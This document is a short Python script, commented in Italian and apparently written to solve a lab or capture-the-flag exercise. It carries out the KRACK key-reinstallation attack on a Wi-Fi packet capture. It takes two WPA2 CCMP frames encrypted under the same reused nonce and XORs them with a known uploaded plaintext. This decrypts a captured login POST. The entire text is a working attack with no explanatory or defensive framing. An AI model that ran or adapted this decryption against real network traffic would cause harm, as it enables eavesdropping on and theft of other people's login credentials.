#!/usr/bin/env python3
"""KRACK su capture-2.pcap: riuso di nonce CCMP con PN 12."""

from scapy.all import Dot11, rdpcap

pkts = rdpcap("capture-2.pcap")
form = open("expense-form.txt", "rb").read()   # plaintext noto (upload pre-attacco)


def ciphertext(n):
    """Cifrato del frame n: body = header CCMP (8) | cifrato | MIC (8)."""
    return bytes(pkts[n - 1][Dot11].payload)[8:-8]


# frame 245: upload del form  (PN 12, prima del reset della chiave)
# frame 422: POST /login     (PN 12, dopo la reinstallazione -> stesso keystream)
# payload TCP = cifrato[48:], 48 = LLC/SNAP (8) + IPv4 (20) + TCP (20)
c1, c2 = ciphertext(245), ciphertext(422)
print(bytes(a ^ b ^ c for a, b, c in zip(c2[48:], c1[48:], form)).decode())
